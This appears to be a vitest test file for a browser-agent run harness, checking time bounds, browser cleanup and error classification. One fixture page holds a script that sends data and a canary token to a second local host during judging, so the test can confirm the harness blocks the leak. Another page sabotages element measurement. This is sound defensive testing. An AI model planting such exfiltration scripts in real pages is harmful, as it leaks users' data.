/**
 * What a run does when something will not finish: a model that is slow, checks that hang, a
 * browser that has to be closed. Each of these must end inside a stated time, leave no browser
 * behind, and be reported as what it was.
 */
import { execFileSync } from 'node:child_process';
import { existsSync } from 'node:fs';
import { mkdtemp, readFile, rm } from 'node:fs/promises';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { demoJourney } from '@agentrypoint/demo-store';
import { type DemoStoreServer, serveDemoStore } from '@agentrypoint/demo-store/serve';
import type { AgentRef, Journey, RunResult, ScriptedAction } from '@agentrypoint/spec';
import { afterAll, beforeAll, describe, expect, test, vi } from 'vitest';
import {
  liveBrowserPids,
  RUN_OVERRUN_LIMIT_SECONDS,
  type RunOptions,
  type RunTrace,
  runOnce,
  runOnceWithTuning,
  runTimeBoundSeconds,
} from './index.ts';

vi.setConfig({ testTimeout: 120_000, hookTimeout: 60_000 });

interface Site {
  url: string;
  requests: string[];
  close(): Promise<void>;
}

type Reply = { status?: number; type?: string; body: string; afterMs?: number } | null;

function listen(handler: (path: string, method: string) => Reply): Promise<Site> {
  const requests: string[] = [];
  const server: Server = createServer((message, response) => {
    message.resume();
    message.on('end', () => {
      requests.push(`${message.method} ${message.url}`);
      const reply = handler((message.url ?? '/').split('?')[0] ?? '/', message.method ?? 'GET');
      if (!reply) return; // never answers
      const send = (): void => {
        response.writeHead(reply.status ?? 200, {
          'content-type': reply.type ?? 'text/html; charset=utf-8',
          'access-control-allow-origin': '*',
        });
        response.end(reply.body);
      };
      if (reply.afterMs) setTimeout(send, reply.afterMs);
      else send();
    });
  });
  return new Promise((resolve) => {
    server.listen(0, '127.0.0.1', () => {
      const { port } = server.address() as AddressInfo;
      resolve({
        url: `http://127.0.0.1:${port}`,
        requests,
        close: () =>
          new Promise((done) => {
            server.close(() => done());
            server.closeAllConnections();
          }),
      });
    });
  });
}

const FINISH = JSON.stringify({
  choices: [
    {
      message: {
        role: 'assistant',
        content: null,
        tool_calls: [
          {
            type: 'function',
            function: { name: 'finish', arguments: '{"success":false,"message":"Stopping."}' },
          },
        ],
      },
    },
  ],
  usage: { prompt_tokens: 10, completion_tokens: 2 },
});

let store: DemoStoreServer;
let outDir: string;
const sites: Site[] = [];

async function site(handler: (path: string, method: string) => Reply): Promise<Site> {
  const started = await listen(handler);
  sites.push(started);
  return started;
}

beforeAll(async () => {
  store = await serveDemoStore({ port: 0 });
  outDir = await mkdtemp(join(tmpdir(), 'agentrypoint-bounds-'));
});

afterAll(async () => {
  await store?.close();
  for (const started of sites) await started.close();
  if (outDir) await rm(outDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 });
});

const options = (overrides: Partial<RunOptions> = {}): RunOptions => ({
  outDir,
  env: {},
  allowLocalhost: true,
  ...overrides,
});

function journeyOn(url: string, script: ScriptedAction[], over: Partial<Journey> = {}): [Journey, AgentRef] {
  const agent: AgentRef = { harness: 'scripted', script };
  return [
    {
      name: 'bounds',
      site: url,
      goal: 'Find out what happens when something will not finish.',
      stop_before: null,
      runs: 1,
      agents: [agent],
      success: [{ url_contains: '/' }],
      limits: { max_steps: 10, timeout_seconds: 60 },
      allow_domains: [],
      mode: 'standard',
      ...over,
    },
    agent,
  ];
}

const written = (result: RunResult, name: string): boolean => existsSync(join(outDir, result.run_id, name));

/** The processes that are this one or were started by it, and still exist. */
function stillRunning(pid: number): number[] {
  try {
    if (process.platform === 'win32') {
      const out = execFileSync(
        'powershell',
        [
          '-NoProfile',
          '-Command',
          `Get-CimInstance Win32_Process -Filter "ProcessId=${pid} OR ParentProcessId=${pid}" | ForEach-Object { $_.ProcessId }`,
        ],
        { encoding: 'utf8', timeout: 20_000, windowsHide: true },
      );
      return out.split(/\s+/).filter(Boolean).map(Number);
    }
    const out = execFileSync('ps', ['-A', '-o', 'pid=,ppid=,pgid='], { encoding: 'utf8', timeout: 20_000 });
    return out
      .split('\n')
      .map((line) => line.trim().split(/\s+/).map(Number))
      .filter(([own, parent, group]) => own === pid || parent === pid || group === pid)
      .map(([own]) => own ?? 0);
  } catch {
    return [];
  }
}

/** Run something while noting every browser process the runner starts, and say what is left of them. */
async function browsersLeftBy(
  work: () => Promise<RunResult>,
): Promise<{ result: RunResult; started: number[]; left: number[] }> {
  const seen = new Set<number>();
  const watch = setInterval(() => {
    for (const pid of liveBrowserPids()) seen.add(pid);
  }, 25);
  let result: RunResult;
  try {
    result = await work();
  } finally {
    clearInterval(watch);
  }
  const started = [...seen];
  // The run has returned. Nothing it started may still exist, now, not a moment later.
  const left = started.flatMap((pid) => stillRunning(pid));
  return { result, started, left };
}

describe('no browser is left behind', () => {
  test('after a run that ends normally', async () => {
    const journey = { ...demoJourney({ baseUrl: store.url, fault: 'none' }), stop_before: 'basket' as const };
    const { result, started, left } = await browsersLeftBy(() =>
      runOnce(journey, journey.agents[0] as AgentRef, options()),
    );
    expect(result.ended_by).toBe('stop_point');
    expect(started).toHaveLength(1);
    expect(left).toEqual([]);
    expect(liveBrowserPids()).toEqual([]);
  });

  test('after a run that runs out of time on a page that never answers', async () => {
    const slow = await site((path) =>
      path === '/hang' ? null : { body: '<!doctype html><title>Slow</title><h1>Slow</h1>' },
    );
    const [journey, agent] = journeyOn(`${slow.url}/`, [{ goto: '/hang' }]);
    const { result, started, left } = await browsersLeftBy(() =>
      runOnceWithTuning(journey, agent, options(), { stepTimeoutMs: 2000 }),
    );
    expect(result.ended_by).toBe('timeout');
    expect(started).toHaveLength(1);
    expect(left).toEqual([]);
  });

  test('after a run that is cancelled part-way through a step', async () => {
    const slow = await site((path) =>
      path === '/hang' ? null : { body: '<!doctype html><title>Slow</title><h1>Slow</h1>' },
    );
    const [journey, agent] = journeyOn(`${slow.url}/`, [{ goto: '/hang' }]);
    const controller = new AbortController();
    setTimeout(() => controller.abort(), 2500);
    const { result, started, left } = await browsersLeftBy(() =>
      runOnce(journey, agent, options({ signal: controller.signal })),
    );
    expect(result).toMatchObject({ status: 'error', error: 'The run was cancelled.' });
    expect(started).toHaveLength(1);
    expect(left).toEqual([]);
  });

  test('after a run that is cancelled while the browser is still starting', async () => {
    const [journey, agent] = journeyOn(`${store.url}/f/none/`, [{ click: 'Blue cotton t-shirt' }]);
    const controller = new AbortController();
    // Chromium takes a few hundred milliseconds to start. This lands in the middle of that.
    setTimeout(() => controller.abort(), 120);
    const { result, left } = await browsersLeftBy(() =>
      runOnce(journey, agent, options({ signal: controller.signal })),
    );
    expect(result).toMatchObject({ status: 'error', error: 'The run was cancelled.' });
    // The browser that turned up after the run had given up on it was ended as it arrived.
    await expect.poll(() => liveBrowserPids(), { timeout: 5000 }).toEqual([]);
    expect(left).toEqual([]);
  });

  test('a browser that takes too long to start is an engine fault, and is not waited for', async () => {
    const [journey, agent] = journeyOn(`${store.url}/f/none/`, [{ click: 'Blue cotton t-shirt' }]);
    const began = performance.now();
    const result = await runOnceWithTuning(journey, agent, options(), {
      stepTimeoutMs: 30_000,
      launchTimeoutMs: 1,
    });
    expect(performance.now() - began).toBeLessThan(10_000);
    expect(result).toMatchObject({ status: 'error', ended_by: 'error', checks: [], cause: null });
    expect(result.error).toBe('Chromium did not start within 0 seconds.');
    expect(written(result, 'result.json')).toBe(true);
    await expect.poll(() => liveBrowserPids(), { timeout: 8000 }).toEqual([]);
  });
});

describe('what ran out of time decides what the run is', () => {
  test('a model that answers after the step limit is an engine fault, not a failed run on the shop', async () => {
    const model = await site(() => ({ type: 'application/json', body: FINISH, afterMs: 5000 }));
    const journey = demoJourney({ baseUrl: store.url, fault: 'none' });
    const began = performance.now();
    const result = await runOnceWithTuning(
      journey,
      { harness: 'playwright', model: 'openai/slow-model' },
      options({ modelOverride: { baseUrl: `${model.url}/v1`, apiKey: 'test-token-0123456789' } }),
      { stepTimeoutMs: 2000 },
    );
    expect(performance.now() - began).toBeLessThan(2000 + 5000);
    // The page had loaded and was waiting. Nothing here is a finding about the shop.
    expect(result).toMatchObject({
      status: 'error',
      ended_by: 'error',
      checks: [],
      cause: null,
      cause_reason: null,
      fix: null,
      false_success: false,
    });
    expect(result.error).toContain(
      'The model did not answer within the step limit of 2 seconds (openai/slow-model)',
    );
    expect(result.error).toContain('not a result about the site');
    expect(result.cause).not.toBe('limit_reached');
    expect(written(result, 'result.json')).toBe(true);
    expect(written(result, 'trace.json')).toBe(true);
    expect(model.requests).toHaveLength(1);
  });

  test('a page that does not answer, with the same model agent, is still a timeout: that is about the shop', async () => {
    let calls = 0;
    const slow = await site((path) =>
      path === '/hang'
        ? null
        : { body: '<!doctype html><title>Slow</title><main><h1>Slow</h1><a href="/hang">Next</a></main>' },
    );
    // The model answers at once: it asks for a page that never comes.
    const model = await site(() => {
      calls++;
      return {
        type: 'application/json',
        body: JSON.stringify({
          choices: [
            {
              message: {
                role: 'assistant',
                content: null,
                tool_calls: [{ type: 'function', function: { name: 'goto', arguments: '{"url":"/hang"}' } }],
              },
            },
          ],
          usage: { prompt_tokens: 10, completion_tokens: 2 },
        }),
      };
    });
    const [journey] = journeyOn(`${slow.url}/`, [], {
      success: [{ text_visible: 'A page that never came' }],
    });
    const result = await runOnceWithTuning(
      journey,
      { harness: 'playwright', model: 'openai/quick-model' },
      options({ modelOverride: { baseUrl: `${model.url}/v1`, apiKey: 'test-token-0123456789' } }),
      { stepTimeoutMs: 2000 },
    );
    expect(calls).toBe(1);
    expect(result).toMatchObject({ status: 'failed', ended_by: 'timeout', cause: 'limit_reached' });
    expect(result.error).toBeUndefined();
  });

  test('success checks that hang are an engine fault: an error run with no cause and no fix', async () => {
    // A model that never answers the judge's question.
    const model = await site(() => null);
    const journey: Journey = {
      ...demoJourney({ baseUrl: store.url, fault: 'none' }),
      stop_before: 'basket',
      success: [{ judge: 'Is a blue t-shirt in the basket?' }],
    };
    const tuning = { stepTimeoutMs: 30_000, judgeTimeoutMs: 2000 };
    const began = performance.now();
    const result = await runOnceWithTuning(
      journey,
      journey.agents[0] as AgentRef,
      options({
        env: { AGENTRYPOINT_MODEL: 'openai/judge' },
        modelOverride: { baseUrl: `${model.url}/v1`, apiKey: 'test-token-0123456789' },
      }),
      tuning,
    );
    const took = performance.now() - began;

    expect(result).toMatchObject({
      status: 'error',
      ended_by: 'error',
      checks: [],
      cause: null,
      cause_reason: null,
      fix: null,
    });
    expect(result.error).toBe(
      'The success checks did not finish within 2 seconds, so the run has no result. This is not a result about the site.',
    );
    // The agent's part is still on record: the run reached the basket.
    expect(result.steps.length).toBeGreaterThan(0);
    expect(written(result, 'result.json')).toBe(true);
    expect(took).toBeLessThan(runTimeBoundSeconds(journey, tuning) * 1000);
  });
});

describe('the one hard bound on how long a run can take', () => {
  test('is the journey time limit plus a fixed allowance for judging and closing', () => {
    const [journey] = journeyOn('https://shop.example/', []);
    expect(RUN_OVERRUN_LIMIT_SECONDS).toBe(45);
    expect(runTimeBoundSeconds(journey)).toBe(60 + 45);
    expect(runTimeBoundSeconds({ limits: { max_steps: 5, timeout_seconds: 1800 } })).toBe(1800 + 45);
    // Shorter limits give a shorter bound, never a longer one.
    expect(runTimeBoundSeconds(journey, { stepTimeoutMs: 1000, judgeTimeoutMs: 2000 })).toBeLessThan(60 + 45);
  });

  test('a run that uses nearly all its time and then has slow checks still ends inside it', async () => {
    // The page takes five of the journey's ten seconds. Then the checks hang for six more.
    const slow = await site((path) =>
      path === '/delayed'
        ? { body: '<!doctype html><title>Late</title><h1>Late</h1>', afterMs: 5000 }
        : {
            body: '<!doctype html><title>Shop</title><main><h1>Shop</h1><a href="/delayed">Slow page</a></main>',
          },
    );
    const model = await site(() => null);
    const [journey, agent] = journeyOn(`${slow.url}/`, [{ goto: '/delayed' }], {
      success: [{ judge: 'Did the page load?' }],
      limits: { max_steps: 5, timeout_seconds: 10 },
    });
    const tuning = { stepTimeoutMs: 30_000, judgeTimeoutMs: 6000 };
    const began = performance.now();
    const result = await runOnceWithTuning(
      journey,
      agent,
      options({
        env: { AGENTRYPOINT_MODEL: 'openai/judge' },
        modelOverride: { baseUrl: `${model.url}/v1`, apiKey: 'test-token-0123456789' },
      }),
      tuning,
    );
    const took = performance.now() - began;

    // It went past the journey's own limit, because judging comes on top of it...
    expect(took).toBeGreaterThan(10_000);
    // ...and it ended inside the stated bound, with the checks cut off at their limit.
    expect(took).toBeLessThan(runTimeBoundSeconds(journey, tuning) * 1000);
    expect(result.status).toBe('error');
    expect(result.error).toContain('The success checks did not finish within 6 seconds');
    expect(result.steps.map((step) => step.outcome)).toEqual(['ok']);
  });
});

describe('the harness stays on the page until the run is closed', () => {
  test('a request the page makes while the result is being judged is still stopped', async () => {
    const other = await site(() => ({ type: 'text/plain', body: 'not the shop' }));
    let judging = false;
    const shop = await site((path) => {
      if (path === '/cart.js') {
        // The judge asks for the cart. The page is told, and the answer is held back a moment,
        // so that what the page then does happens while the checks are still running.
        judging = true;
        return { type: 'application/json', body: '{"item_count":0,"items":[]}', afterMs: 900 };
      }
      if (path === '/judging') return { type: 'text/plain', body: judging ? 'yes' : 'no' };
      return {
        body: `<!doctype html><title>Shop</title><main><h1>Shop</h1><a href="/">Home</a></main><script>
const timer = setInterval(async () => {
  if ((await (await fetch('/judging')).text()) !== 'yes') return;
  clearInterval(timer);
  fetch('${other.url}/sent-during-judging', { method: 'POST', body: 'late', mode: 'no-cors' }).catch(() => {});
  new Image().src = '${other.url}/pixel?c=AP-CANARY-LATE123456';
}, 40);
</script>`,
      };
    });
    const [journey, agent] = journeyOn(`${shop.url}/`, [{ click: 'Home' }], {
      success: [{ basket_has: { text: 'shirt' } }],
    });
    const result = await runOnce(journey, agent, options());

    expect(shop.requests).toContain('GET /cart.js');
    // Nothing reached the other site: not the request, not the canary.
    expect(other.requests).toEqual([]);
    // Both attempts are in the run's evidence, so they were seen and stopped, not merely missed.
    expect(result.findings.map((finding) => finding.kind)).toContain('canary_leak');
    const trace = JSON.parse(await readFile(join(outDir, result.run_id, 'trace.json'), 'utf8')) as RunTrace;
    expect(
      trace.network.some(
        (entry) =>
          entry.outcome === 'blocked' &&
          entry.method === 'POST' &&
          entry.url === `${other.url}/sent-during-judging`,
      ),
    ).toBe(true);
  });
});

describe('a step that throws is an error result, never an unhandled rejection', () => {
  const unhandled: unknown[] = [];
  const note = (reason: unknown): void => {
    unhandled.push(reason);
  };

  test('two failed model calls in a row', async () => {
    const model = await site(() => ({ status: 500, type: 'application/json', body: '{"error":"down"}' }));
    process.on('unhandledRejection', note);
    try {
      const journey = demoJourney({ baseUrl: store.url, fault: 'none' });
      const result = await runOnce(
        journey,
        { harness: 'playwright', model: 'openai/down' },
        options({ modelOverride: { baseUrl: `${model.url}/v1`, apiKey: 'test-token-0123456789' } }),
      );
      await new Promise((resolve) => setTimeout(resolve, 300));
      expect(result).toMatchObject({ status: 'error', ended_by: 'error', checks: [], cause: null });
      expect(result.error).toBe('The model call failed: The openai request failed with status 500.');
      // The first failure cost a step, which is on record. The second ended the run.
      expect(result.steps).toHaveLength(1);
      expect(result.steps[0]).toMatchObject({ outcome: 'failed' });
      for (const file of ['result.json', 'trace.json', 'video.webm'])
        expect(written(result, file), file).toBe(true);
      expect(unhandled).toEqual([]);
      expect(liveBrowserPids()).toEqual([]);
    } finally {
      process.off('unhandledRejection', note);
    }
  });

  test('a page that makes looking at it throw', async () => {
    // The harness reads a page by measuring its elements. This page makes measuring throw.
    const hostile = await site(() => ({
      body: `<!doctype html><title>Hostile</title><main><h1>Hostile</h1><a href="/">Home</a></main>
<script>Element.prototype.getBoundingClientRect = () => { throw new Error('this page will not be looked at'); };</script>`,
    }));
    process.on('unhandledRejection', note);
    try {
      const [journey, agent] = journeyOn(`${hostile.url}/`, [{ click: 'Home' }]);
      const result = await runOnce(journey, agent, options());
      await new Promise((resolve) => setTimeout(resolve, 300));
      expect(result).toMatchObject({
        status: 'error',
        ended_by: 'error',
        checks: [],
        cause: null,
        steps: [],
      });
      expect(result.error).toContain('this page will not be looked at');
      for (const file of ['result.json', 'trace.json']) expect(written(result, file), file).toBe(true);
      expect(unhandled).toEqual([]);
      expect(liveBrowserPids()).toEqual([]);
    } finally {
      process.off('unhandledRejection', note);
    }
  });
});
